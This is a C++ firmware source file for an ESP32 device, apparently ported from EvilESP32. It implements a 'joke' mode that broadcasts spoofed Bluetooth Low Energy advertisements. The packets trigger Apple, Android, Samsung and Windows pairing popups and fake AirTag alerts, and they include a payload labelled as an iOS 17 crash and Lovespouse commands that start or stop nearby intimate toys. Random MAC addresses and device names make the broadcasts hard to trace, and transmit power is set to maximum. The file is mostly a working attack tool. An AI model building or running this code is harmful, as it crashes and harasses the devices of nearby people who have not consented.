#include "defines.h"

#if APPLE_JOKE
#include "appleJoke.h"

#include "esp_bt.h"
#include "esp_gap_ble_api.h"
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEServer.h>

#include "devices.hpp"

#define ADV_MIN_INTERVAL 0x00A0
#define ADV_MAX_INTERVAL 0x00C0

BLEAdvertising *pAdvertising = nullptr;
BLEServer *pServer = nullptr;

bool appleJokeRunning = false;
int appleDelay = 1500;

enum DeviceCategory : uint8_t {
    CATEGORY_APPLE_START = 0,
    DEVICE_APPLE_AUDIO_SETUP = 0,
    DEVICE_APPLE_ACTION_MODAL = 1,
    DEVICE_APPLE_IOS17_CRASH = 2,
    DEVICE_APPLE_AIRTAG = 3,
    DEVICE_APPLE_NOT_YOUR_DEVICE = 4,
    CATEGORY_APPLE_END = 4,

    CATEGORY_ANDROID_START = 5,
    DEVICE_ANDROID_FAST_PAIR = 5,
    DEVICE_ANDROID_FAST_PAIR_DEBUG = 6,
    DEVICE_ANDROID_FAST_PAIR_NON_PROD = 7,
    DEVICE_ANDROID_FAST_PAIR_PHONE = 8,
    DEVICE_ANDROID_SAMSUNG_BUDS = 9,
    DEVICE_ANDROID_SAMSUNG_WATCH = 10,
    CATEGORY_ANDROID_END = 10,

    CATEGORY_PC_START = 11,
    DEVICE_PC_MICROSOFT_SWIFT_PAIR = 11,
    CATEGORY_PC_END = 11,

    CATEGORY_OTHER_START = 12,
    DEVICE_OTHER_LOVESPOUSE_PLAY = 12,
    DEVICE_OTHER_LOVESPOUSE_STOP = 13,
    CATEGORY_OTHER_END = 13,

    DEVICE_CATEGORY_COUNT = 14
};

struct CategoryGroup {
    int startCategory;
    int endCategory;
};

static const CategoryGroup s_categoryGroups[] = {
    {CATEGORY_APPLE_START, CATEGORY_APPLE_END},
    {CATEGORY_ANDROID_START, CATEGORY_ANDROID_END},
    {CATEGORY_PC_START, CATEGORY_PC_END},
    {CATEGORY_OTHER_START, CATEGORY_OTHER_END}
};
static const int NUM_GROUPS = sizeof(s_categoryGroups) / sizeof(s_categoryGroups[0]);

struct CategoryMeta {
    const void *arr;
    int count;
    size_t elemSize;
    void (*filler)(BLEAdvertisementData &, const void *);
    uint8_t pduType;
    DeviceCategory category;
};

static int s_globalRoundIdx = 0;
static int s_groupCurrentIdx[NUM_GROUPS] = {0};

static const char *const s_deviceNamePool[] = {
    "FreeBuds SE", "FreeBuds 5i", "FreeBuds 6i", "FreeBuds Pro 2", "FreeBuds Pro 3",
    "Earbuds X5", "Earbuds X6", "Earbuds 3 Pro", "Earbuds X7",
    "Redmi Buds 4", "Redmi Buds 5", "Xiaomi Buds 4", "Xiaomi Buds 5",
    "Enco Air3", "Enco Free3", "OnePlus Buds",
    "Lolli Pods", "Zero Air", "TWS1 Pro", "Galaxy Buds2", "Galaxy Buds Pro", "Soundcore Liberty 4",
    "Jabra Elite 10", "Sony LinkBuds S", "Bose QC Ultra",
    "Nothing Ear (2)", "Oppo Enco X2", "Xiaomi Buds 3"
};
static const size_t NAME_POOL_COUNT = sizeof(s_deviceNamePool) / sizeof(s_deviceNamePool[0]);

static void fillApplePacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[APPLE_AUDIO_PACKET_LEN];
    size_t len = 0;
    generatePacket(*static_cast<const AppleDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillFastPairPacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t flagsAndTx[] = {0x02, 0x01, 0x06, 0x02, 0x0A, 0xF8};
    ad.addData(reinterpret_cast<char *>(flagsAndTx), sizeof(flagsAndTx));
    uint8_t packet[FAST_PAIR_PACKET_LEN];
    size_t len = 0;
    generateFastPairPacket(*static_cast<const FastPairDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillAppleActionModalPacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[APPLE_ACTION_MODAL_LEN];
    size_t len = 0;
    generateAppleActionModalPacket(*static_cast<const AppleActionModalDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillAppleIos17CrashPacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[APPLE_IOS17_CRASH_LEN];
    size_t len = 0;
    generateAppleIos17CrashPacket(*static_cast<const AppleIos17CrashDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillAppleAirtagPacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[APPLE_AIRTAG_PACKET_LEN];
    size_t len = 0;
    generateAppleAirtagPacket(*static_cast<const AppleAirtagDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillAppleNotYourDevicePacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[APPLE_NOT_YOUR_DEVICE_LEN];
    size_t len = 0;
    generateAppleNotYourDevicePacket(*static_cast<const AppleNotYourDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillSamsungBudsPacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[SAMSUNG_BUDS_PACKET_LEN];
    size_t len = 0;
    generateSamsungBudsPacket(*static_cast<const SamsungBudsDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillSamsungWatchPacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[SAMSUNG_WATCH_PACKET_LEN];
    size_t len = 0;
    generateSamsungWatchPacket(*static_cast<const SamsungWatchDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillLovespousePacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t packet[LOVESPOUSE_PACKET_LEN];
    size_t len = 0;
    generateLovespousePacket(*static_cast<const LovespouseDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static void fillSwiftPairPacket(BLEAdvertisementData &ad, const void *devPtr) {
    uint8_t flags[] = {0x02, 0x01, 0x06};
    ad.addData(reinterpret_cast<char *>(flags), sizeof(flags));
    uint8_t packet[SWIFT_PAIR_PACKET_LEN];
    size_t len = 0;
    generateSwiftPairPacket(*static_cast<const SwiftPairDevice *>(devPtr), packet, len);
    ad.addData(reinterpret_cast<char *>(packet), len);
}

static const CategoryMeta s_categories[DEVICE_CATEGORY_COUNT] = {
    {ALL_DEVICES, NUM_APPLE_DEVICES, sizeof(ALL_DEVICES[0]), fillApplePacket, 0, DEVICE_APPLE_AUDIO_SETUP},
    {APPLE_ACTION_MODAL_DEVICES, NUM_APPLE_ACTION_MODAL_DEVICES, sizeof(APPLE_ACTION_MODAL_DEVICES[0]), fillAppleActionModalPacket, 0, DEVICE_APPLE_ACTION_MODAL},
    {APPLE_IOS17_CRASH_DEVICES, NUM_APPLE_IOS17_CRASH_DEVICES, sizeof(APPLE_IOS17_CRASH_DEVICES[0]), fillAppleIos17CrashPacket, 0, DEVICE_APPLE_IOS17_CRASH},
    {APPLE_AIRTAG_DEVICES, NUM_APPLE_AIRTAG_DEVICES, sizeof(APPLE_AIRTAG_DEVICES[0]), fillAppleAirtagPacket, 0, DEVICE_APPLE_AIRTAG},
    {APPLE_NOT_YOUR_DEVICE_DEVICES, NUM_APPLE_NOT_YOUR_DEVICE_DEVICES, sizeof(APPLE_NOT_YOUR_DEVICE_DEVICES[0]), fillAppleNotYourDevicePacket, 0, DEVICE_APPLE_NOT_YOUR_DEVICE},

    {FAST_PAIR_DEVICES, NUM_FASTPAIR_DEVICES, sizeof(FAST_PAIR_DEVICES[0]), fillFastPairPacket, 1, DEVICE_ANDROID_FAST_PAIR},
    {FAST_PAIR_DEBUG_DEVICES, NUM_FAST_PAIR_DEBUG_DEVICES, sizeof(FAST_PAIR_DEBUG_DEVICES[0]), fillFastPairPacket, 1, DEVICE_ANDROID_FAST_PAIR_DEBUG},
    {FAST_PAIR_NON_PRODUCTION_DEVICES, NUM_FAST_PAIR_NON_PRODUCTION_DEVICES, sizeof(FAST_PAIR_NON_PRODUCTION_DEVICES[0]), fillFastPairPacket, 1, DEVICE_ANDROID_FAST_PAIR_NON_PROD},
    {FAST_PAIR_PHONE_SETUP_DEVICES, NUM_FAST_PAIR_PHONE_SETUP_DEVICES, sizeof(FAST_PAIR_PHONE_SETUP_DEVICES[0]), fillFastPairPacket, 1, DEVICE_ANDROID_FAST_PAIR_PHONE},
    {SAMSUNG_BUDS_DEVICES, NUM_SAMSUNG_BUDS_DEVICES, sizeof(SAMSUNG_BUDS_DEVICES[0]), fillSamsungBudsPacket, 0, DEVICE_ANDROID_SAMSUNG_BUDS},
    {SAMSUNG_WATCH_DEVICES, NUM_SAMSUNG_WATCH_DEVICES, sizeof(SAMSUNG_WATCH_DEVICES[0]), fillSamsungWatchPacket, 0, DEVICE_ANDROID_SAMSUNG_WATCH},

    {SWIFT_PAIR_DEVICES, NUM_SWIFT_PAIR_DEVICES, sizeof(SWIFT_PAIR_DEVICES[0]), fillSwiftPairPacket, 1, DEVICE_PC_MICROSOFT_SWIFT_PAIR},

    {LOVESPOUSE_PLAY_DEVICES, NUM_LOVESPOUSE_PLAY_DEVICES, sizeof(LOVESPOUSE_PLAY_DEVICES[0]), fillLovespousePacket, 0, DEVICE_OTHER_LOVESPOUSE_PLAY},
    {LOVESPOUSE_STOP_DEVICES, NUM_LOVESPOUSE_STOP_DEVICES, sizeof(LOVESPOUSE_STOP_DEVICES[0]), fillLovespousePacket, 0, DEVICE_OTHER_LOVESPOUSE_STOP},
};

static int getGroupTotalCount(int groupIdx) {
    int total = 0;
    for (int c = s_categoryGroups[groupIdx].startCategory; c <= s_categoryGroups[groupIdx].endCategory; c++) {
        total += s_categories[c].count;
    }
    return total;
}

static bool getDeviceInGroup(int groupIdx, int offset, const CategoryMeta *&outMeta, const void *&outElem) {
    int remaining = offset;
    for (int c = s_categoryGroups[groupIdx].startCategory; c <= s_categoryGroups[groupIdx].endCategory; c++) {
        if (remaining < s_categories[c].count) {
            outMeta = &s_categories[c];
            outElem = static_cast<const uint8_t *>(s_categories[c].arr) + (remaining * s_categories[c].elemSize);
            return true;
        }
        remaining -= s_categories[c].count;
    }
    return false;
}

static void generateRandomMac(esp_bd_addr_t addr) {
    addr[0] = 0xC0 | (betterRandom(64));
    for (int i = 1; i < 6; i++) {
        addr[i] = betterRandom(256);
    }
}

static void updateRandomDeviceName() {
    const char *baseName = s_deviceNamePool[betterRandom(NAME_POOL_COUNT)];
    if (betterRandom(2) == 1) {
        char nameBuf[24];
        snprintf(nameBuf, sizeof(nameBuf), "%s %X", baseName, (unsigned int)betterRandom(16));
        esp_ble_gap_set_device_name(nameBuf);
    } else {
        esp_ble_gap_set_device_name(baseName);
    }
}

static const char *const s_groupNames[NUM_GROUPS] = {
    "Apple",
    "Android",
    "PC",
    "Other"
};

enum BroadcastMode : uint8_t {
    MODE_ALL = 0,
    MODE_APPLE = 1,
    MODE_ANDROID = 2,
    MODE_PC = 3,
    MODE_COUNT = 4
};

static const char *const s_modeNames[MODE_COUNT] = {
    "ALL",
    "Apple",
    "Android",
    "PC (Swift)"
};

static BroadcastMode s_mode = MODE_ALL;
static unsigned long s_lastUiUpdateMs = 0;
static unsigned long s_startMs = 0;
static String s_lastStatus = "Starting...";

static void drawAppleJokeScreen(bool fullRefresh) {
    dis->fillScreen(SCWhite);
    writeTextCenterReplaceBack("Mode: " + String(s_modeNames[s_mode]), 30);
    writeTextCenterReplaceBack("Delay: " + String(appleDelay) + " ms", 75);
    writeTextCenterReplaceBack(s_lastStatus, 120);
    writeTextCenterReplaceBack("Menu:Mode Up/Dn", 168);
    dUChange = true;
    disUp(fullRefresh);
}

static void updateAppleJokeStatus(String status, bool forceRefresh) {
    if (status.length() > 22) {
        status = status.substring(0, 22);
    }
    s_lastStatus = status;
    unsigned long now = millis();
    if (forceRefresh || (now - s_lastUiUpdateMs >= 4000)) {
        s_lastUiUpdateMs = now;
        drawAppleJokeScreen(false);
    }
}

void initAppleJoke() {
    appleJokeRunning = true;
    debugLog("Executing initAppleJoke (EvilESP32 port)");
    s_lastStatus = "Starting...";
    s_lastUiUpdateMs = millis();
    s_startMs = s_lastUiUpdateMs;

    s_globalRoundIdx = 0;
    for (int i = 0; i < NUM_GROUPS; i++) {
        s_groupCurrentIdx[i] = 0;
    }

    BLEDevice::init(APPLE_JOKE_DEVICE_NAME);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_SCAN, ESP_PWR_LVL_P9);

    pServer = BLEDevice::createServer();
    if (pServer) {
        pAdvertising = pServer->getAdvertising();
        BLEService *pFpService = pServer->createService(BLEUUID("FE2C1233-8366-4814-8EB0-01DE32100BEA"));
        if (pFpService) {
            BLECharacteristic *pModelChar = pFpService->createCharacteristic(
                BLEUUID("FE2C1233-8366-4814-8EB0-01DE32100BEA"),
                BLECharacteristic::PROPERTY_READ
            );
            uint8_t modelId[3] = {0x8A, 0x8F, 0x23};
            pModelChar->setValue(modelId, 3);
            pFpService->createCharacteristic(
                BLEUUID("FE2C1234-8366-4814-8EB0-01DE32100BEA"),
                BLECharacteristic::PROPERTY_WRITE | BLECharacteristic::PROPERTY_INDICATE
            );
            pFpService->createCharacteristic(
                BLEUUID("FE2C1235-8366-4814-8EB0-01DE32100BEA"),
                BLECharacteristic::PROPERTY_WRITE
            );
            pFpService->createCharacteristic(
                BLEUUID("FE2C1236-8366-4814-8EB0-01DE32100BEA"),
                BLECharacteristic::PROPERTY_WRITE
            );
            pFpService->start();
        }
    }

    if (pAdvertising) {
        pAdvertising->setScanResponse(false);
        pAdvertising->setMinInterval(ADV_MIN_INTERVAL);
        pAdvertising->setMaxInterval(ADV_MAX_INTERVAL);
        esp_bd_addr_t initAddr;
        generateRandomMac(initAddr);
        pAdvertising->setDeviceAddress(initAddr, BLE_ADDR_TYPE_RANDOM);
    }
    appleDelay = 1500;
    drawAppleJokeScreen(true);
}

void loopAppleJoke() {
    if (APPLE_JOKE_TIMEOUT_MS > 0 && (millis() - s_startMs >= APPLE_JOKE_TIMEOUT_MS)) {
        debugLog("Apple joke auto-stop timeout reached");
        switchBack();
        return;
    }
    resetSleepDelay();
    if (!pAdvertising) {
        delayTask(100);
        return;
    }

    int targetGroupIdx = -1;
    const CategoryMeta *meta = nullptr;
    const void *elem = nullptr;

    if (s_mode == MODE_ALL) {
        for (int attempts = 0; attempts < NUM_GROUPS * 2; attempts++) {
            int groupIdx = s_globalRoundIdx % NUM_GROUPS;
            s_globalRoundIdx++;
            if (s_groupCurrentIdx[groupIdx] < getGroupTotalCount(groupIdx)) {
                if (getDeviceInGroup(groupIdx, s_groupCurrentIdx[groupIdx], meta, elem)) {
                    targetGroupIdx = groupIdx;
                    break;
                }
            }
        }
    } else if (s_mode == MODE_APPLE) {
        int count = s_categories[DEVICE_APPLE_AUDIO_SETUP].count;
        if (s_groupCurrentIdx[0] >= count) s_groupCurrentIdx[0] = 0;
        targetGroupIdx = 0;
        meta = &s_categories[DEVICE_APPLE_AUDIO_SETUP];
        elem = static_cast<const uint8_t *>(meta->arr) + (s_groupCurrentIdx[0] * meta->elemSize);
    } else if (s_mode == MODE_ANDROID) {
        int count = s_categories[DEVICE_ANDROID_FAST_PAIR].count;
        if (s_groupCurrentIdx[1] >= count) s_groupCurrentIdx[1] = 0;
        targetGroupIdx = 1;
        meta = &s_categories[DEVICE_ANDROID_FAST_PAIR];
        elem = static_cast<const uint8_t *>(meta->arr) + (s_groupCurrentIdx[1] * meta->elemSize);
    } else if (s_mode == MODE_PC) {
        int count = s_categories[DEVICE_PC_MICROSOFT_SWIFT_PAIR].count;
        if (s_groupCurrentIdx[2] >= count) s_groupCurrentIdx[2] = 0;
        targetGroupIdx = 2;
        meta = &s_categories[DEVICE_PC_MICROSOFT_SWIFT_PAIR];
        elem = static_cast<const uint8_t *>(meta->arr) + (s_groupCurrentIdx[2] * meta->elemSize);
    }

    if (targetGroupIdx >= 0 && meta && elem) {
        const char *devName = *reinterpret_cast<const char *const *>(elem);
        debugLog("EvilESP32: " + String(devName));
        s_lastStatus = String(s_groupNames[targetGroupIdx]) + ": " + String(devName);
        if (s_lastStatus.length() > 22) {
            s_lastStatus = s_lastStatus.substring(0, 22);
        }

        esp_bd_addr_t advAddr;
        generateRandomMac(advAddr);
        if (!pAdvertising->setDeviceAddress(advAddr, BLE_ADDR_TYPE_RANDOM)) {
            s_lastStatus = "ERR: setAddr";
        }
        updateRandomDeviceName();

        BLEAdvertisementData ad;
        meta->filler(ad, elem);

        bool isFastPair = (meta->category >= DEVICE_ANDROID_FAST_PAIR && meta->category <= DEVICE_ANDROID_FAST_PAIR_PHONE);
        if (meta->category == DEVICE_ANDROID_SAMSUNG_BUDS) {
            pAdvertising->setScanResponse(true);
            BLEAdvertisementData scanRsp;
            uint8_t scanData[] = {
                0x10, 0xFF, 0x75, 0x00,
                0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                0x00, 0x00, 0x00, 0x00
            };
            scanRsp.addData(reinterpret_cast<char *>(scanData), sizeof(scanData));
            pAdvertising->setScanResponseData(scanRsp);
        }
        else {
            pAdvertising->setScanResponse(false);
        }
        if (isFastPair) {
            uint8_t serviceUUID_AD[] = {0x03, 0x03, 0x2C, 0xFE};
            ad.addData(reinterpret_cast<char *>(serviceUUID_AD), sizeof(serviceUUID_AD));
        }

        pAdvertising->setAdvertisementType(meta->pduType == 1 ? ADV_TYPE_IND : ADV_TYPE_NONCONN_IND);
        if (!pAdvertising->setAdvertisementData(ad)) {
            s_lastStatus = "ERR: advData";
        }
        delayTask(20);
        if (!pAdvertising->start()) {
            s_lastStatus = "ERR: advStart";
        }

        s_groupCurrentIdx[targetGroupIdx]++;
    }

    bool ignoreDelay = false;
    switch (useButton()) {
        case Menu:
            s_mode = static_cast<BroadcastMode>((s_mode + 1) % MODE_COUNT);
            for (int i = 0; i < NUM_GROUPS; i++) {
                s_groupCurrentIdx[i] = 0;
            }
            s_globalRoundIdx = 0;
            ignoreDelay = true;
            break;
        case Up:
            appleDelay += 100;
            checkMaxMin(&appleDelay, 15000, 200, false);
            ignoreDelay = true;
            break;
        case Down:
            appleDelay -= 100;
            checkMaxMin(&appleDelay, 15000, 200, false);
            ignoreDelay = true;
            break;
        case LongUp:
            appleDelay += 300;
            checkMaxMin(&appleDelay, 15000, 200, false);
            ignoreDelay = true;
            break;
        case LongDown:
            appleDelay -= 300;
            checkMaxMin(&appleDelay, 15000, 200, false);
            ignoreDelay = true;
            break;
    }

    if (ignoreDelay) {
        updateAppleJokeStatus(s_lastStatus, true);
    } else {
        updateAppleJokeStatus(s_lastStatus, false);
        delayTask(appleDelay);
    }
    pAdvertising->stop();

    bool allDone = true;
    for (int i = 0; i < NUM_GROUPS; i++) {
        if (s_groupCurrentIdx[i] < getGroupTotalCount(i)) {
            allDone = false;
            break;
        }
    }
    if (allDone) {
        for (int i = 0; i < NUM_GROUPS; i++) {
            s_groupCurrentIdx[i] = 0;
        }
        s_globalRoundIdx = 0;
    }
}

void exitAppleJoke() {
    debugLog("Executing exitAppleJoke");
    if (pAdvertising) {
        pAdvertising->stop();
        pAdvertising = nullptr;
    }
    pServer = nullptr;
    BLEDevice::deinit(false);
    appleJokeRunning = false;
}

#endif
